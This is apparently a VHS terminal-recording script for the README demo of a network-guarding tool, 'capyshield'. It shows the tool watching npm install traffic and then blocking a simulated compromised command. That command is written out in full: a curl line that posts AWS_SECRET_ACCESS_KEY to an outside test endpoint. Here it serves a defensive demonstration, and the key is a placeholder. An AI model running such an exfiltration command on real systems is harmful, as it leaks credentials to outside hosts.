# Terminal demo for the README. Render from the repo root (needs network):
#   cargo build --release && vhs docs/demos/watch.tape
# Output: docs/public/demos/watch.gif

Output docs/public/demos/watch.gif

Set Shell "bash"
Set FontSize 14
Set Width 1280
Set Height 620
Set Padding 24
Set Theme "Catppuccin Mocha"
Set TypingSpeed 25ms

# Off-camera setup: local binary on PATH, empty npm cache (so real traffic shows),
# a throwaway HOME with a local CA (so no personal paths show up), a throwaway
# project, and a fake AWS key in the environment.
Hide
Type `export PATH="$PWD/target/release:$PATH" npm_config_cache="$(mktemp -d)" HOME="$(mktemp -d)" PS1='$ '`
Enter
Type `(cd "$(mktemp -d)" && capyshield init >/dev/null 2>&1)`
Enter
Type `cd "$(mktemp -d)" && echo '{"dependencies":{"left-pad":"1.3.0"}}' > package.json`
Enter
Type `export AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG+bPxRfiCYEXAMPLEKEY && clear`
Enter
Show

# 1. Zero-config audit: what does `npm install` talk to?
Type "# What does npm install talk to?"
Sleep 600ms
Enter
Type "capyshield watch -- npm install --no-audit --no-fund"
Sleep 400ms
Enter
Sleep 3.5s

Enter

# 2. Enforce: an injected command tries to exfiltrate a secret over HTTPS.
Type "# A compromised script tries to exfiltrate AWS_SECRET_ACCESS_KEY"
Sleep 600ms
Enter
Type `capyshield guard --tls mitm -- curl -s -d "k=$AWS_SECRET_ACCESS_KEY" https://httpbin.org/post`
Sleep 400ms
Enter
Sleep 2.5s
Type `echo "exit code: $?"`
Sleep 400ms
Enter
Sleep 3s
